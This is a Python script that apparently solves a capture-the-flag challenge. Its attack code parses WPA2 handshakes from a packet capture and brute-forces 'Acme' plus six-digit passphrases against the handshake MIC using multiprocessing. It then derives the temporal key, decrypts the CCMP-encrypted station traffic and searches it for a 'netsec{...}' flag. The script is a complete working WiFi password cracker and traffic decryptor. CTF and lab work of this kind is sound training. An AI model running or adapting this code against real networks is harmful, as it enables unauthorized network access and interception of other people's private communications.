#!/usr/bin/env python3
import os
import sys, struct, hmac, hashlib, binascii
from multiprocessing import Pool
from scapy.all import rdpcap, Dot11, Dot11Beacon, Dot11Elt, EAPOL, Dot11CCMP
from Crypto.Cipher import AES

PCAP = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(os.path.abspath(__file__)), "capture-1.pcap")

# WPA2 crypto helpers: PRF, PTK, MIC
def prf512(pmk, label, b):
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + b + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]

def ptk_from_pmk(pmk, aa, sa, anonce, snonce):
    b = min(aa, sa) + max(aa, sa) + min(anonce, snonce) + max(anonce, snonce)
    return prf512(pmk, b"Pairwise key expansion", b)

def mic_ok(ptk, eapol_frame, want_mic, ver):
    kck = ptk[:16]
    data = eapol_frame[:81] + b"\x00" * 16 + eapol_frame[97:]
    if ver == 1:
        m = hmac.new(kck, data, hashlib.md5).digest()
    else:
        m = hmac.new(kck, data, hashlib.sha1).digest()[:16]
    return m == want_mic

# parse beacons and EAPOL handshakes from the capture
def mac2bytes(m):
    return binascii.unhexlify(m.replace(":", ""))

def parse():
    pkts = rdpcap(PCAP)
    ssid_of = {}
    for p in pkts:
        if p.haslayer(Dot11Beacon):
            el = p.getlayer(Dot11Elt)
            try:
                ssid_of[p.addr2] = el.info.decode(errors="replace")
            except Exception:
                pass
    hs = {}
    for p in pkts:
        if not p.haslayer(EAPOL):
            continue
        d = p[Dot11]
        raw = bytes(p[EAPOL])
        key_info = struct.unpack(">H", raw[5:7])[0]
        nonce = raw[17:49]
        mic = raw[81:97]
        src, dst = d.addr2, d.addr1
        bssid = d.addr3
        sta = dst if src == bssid else src
        key = (bssid, sta)
        e = hs.setdefault(key, {})
        ack = bool(key_info & 0x80)
        mic_flag = bool(key_info & 0x100)
        secure = bool(key_info & 0x200)
        install = bool(key_info & 0x40)
        ver = key_info & 0x07
        if src == bssid and ack and not mic_flag:
            e["anonce"] = nonce
        elif src == sta and mic_flag and not install and not secure:
            e.setdefault("snonce", nonce)
            e.setdefault("mic", mic)
            e.setdefault("eapol", raw)
            e.setdefault("ver", ver)
        elif src == bssid and mic_flag and (install or secure):
            e["msg3"] = True
        elif src == sta and mic_flag and secure:
            e["msg4"] = True
    return pkts, ssid_of, hs

# brute-force the passphrase and check the msg2 MIC
_W = {}

def _init(ssid, targets):
    _W["ssid"] = ssid.encode()
    _W["targets"] = targets

def _try(start_end):
    start, end = start_end
    ssid = _W["ssid"]; targets = _W["targets"]
    found = {}
    for n in range(start, end):
        pw = b"Acme%06d" % n
        pmk = hashlib.pbkdf2_hmac("sha1", pw, ssid, 4096, 32)
        for (idx, aa, sa, an, sn, eapol, mic, ver) in targets:
            if idx in found:
                continue
            ptk = ptk_from_pmk(pmk, aa, sa, an, sn)
            if mic_ok(ptk, eapol, mic, ver):
                found[idx] = pw.decode()
        if len(found) == len(targets):
            break
    return found

def crack_ssid(ssid, infos):
    targets = [(i, mac2bytes(info["bssid"]), mac2bytes(info["sta"]),
                info["anonce"], info["snonce"], info["eapol"], info["mic"], info["ver"])
               for i, info in infos]
    CHUNK = 2000
    chunks = [(i, min(i + CHUNK, 1_000_000)) for i in range(0, 1_000_000, CHUNK)]
    result = {}
    need = len(targets)
    with Pool(initializer=_init, initargs=(ssid, targets)) as pool:
        for part in pool.imap_unordered(_try, chunks):
            result.update(part)
            if len(result) >= need:
                pool.terminate()
                break
    return result

# CCMP decryption with the derived TK
def ccmp_decrypt_frame(p, tk):
    d = p[Dot11]
    ccmp = p[Dot11CCMP]
    a2 = mac2bytes(d.addr2)
    pn = bytes([ccmp.PN5, ccmp.PN4, ccmp.PN3, ccmp.PN2, ccmp.PN1, ccmp.PN0])
    prio = 0
    nonce = bytes([prio]) + a2 + pn
    data = bytes(ccmp.data)  # encrypted payload + 8-byte MIC
    enc = data[:-8]
    cipher = AES.new(tk, AES.MODE_CTR, nonce=b"\x01" + nonce, initial_value=1)  # counter starts at 1
    return cipher.decrypt(enc)

def main():
    pkts, ssid_of, hs = parse()

    for b, s in ssid_of.items():
        pass

    # count CCMP data frames per (bssid, sta)
    bssids = set(ssid_of)
    ccmp_cnt = {}
    for p in pkts:
        if p.haslayer(Dot11CCMP):
            d = p[Dot11]
            if d.addr1 in bssids:
                bssid, sta = d.addr1, d.addr2
            elif d.addr2 in bssids:
                bssid, sta = d.addr2, d.addr1
            else:
                continue
            ccmp_cnt[(bssid, sta)] = ccmp_cnt.get((bssid, sta), 0) + 1

    hslist = []
    for (bssid, sta), e in hs.items():
        if "anonce" not in e or "snonce" not in e:
            continue
        ssid = ssid_of.get(bssid, "?")
        nccmp = ccmp_cnt.get((bssid, sta), 0)
        associated = bool(e.get("msg3") or e.get("msg4")) and nccmp > 0
        info = dict(bssid=bssid, sta=sta, ssid=ssid, nccmp=nccmp,
                    associated=associated, **e)
        hslist.append(info)

    # crack each handshake independently; SSID is the salt
    for info in hslist:
        info["pw"] = None
    by_ssid = {}
    for i, info in enumerate(hslist):
        by_ssid.setdefault(info["ssid"], []).append((i, info))
    for ssid, infos in by_ssid.items():
        res = crack_ssid(ssid, infos)
        for idx, pw in res.items():
            hslist[idx]["pw"] = pw

    # pick the associated Acme-WiFi station that cracked
    target_hs = None
    for info in hslist:
        if info["associated"] and info["ssid"] == "Acme-WiFi" and info["pw"]:
            if target_hs is None or info["nccmp"] > target_hs["nccmp"]:
                target_hs = info

    if target_hs is None:
        return

    # decrypt associated stations and scan for the flag
    import re
    flag = None
    for info in hslist:
        if not (info["associated"] and info["ssid"] == "Acme-WiFi" and info["pw"]):
            continue
        pmk = hashlib.pbkdf2_hmac("sha1", info["pw"].encode(), info["ssid"].encode(), 4096, 32)
        ptk = ptk_from_pmk(pmk, mac2bytes(info["bssid"]), mac2bytes(info["sta"]),
                           info["anonce"], info["snonce"])
        tk = ptk[32:48]
        bssid = info["bssid"]; sta = info["sta"]
        blobs = []
        for p in pkts:
            if not p.haslayer(Dot11CCMP):
                continue
            d = p[Dot11]
            if d.addr2 != sta or d.addr1 != bssid:  # station uplink only
                continue
            pt = ccmp_decrypt_frame(p, tk)
            if pt[:6] == b"\xaa\xaa\x03\x00\x00\x00":  # strip LLC/SNAP
                pt = pt[8:]
            blobs.append(pt)
        reassembled = b"".join(blobs)
        m = re.search(rb"netsec\{[0-9a-fA-F]+\}", reassembled)
        if m:
            flag = m.group().decode()

    print("  " + (flag if flag else "NOT FOUND"))

if __name__ == "__main__":
    main()
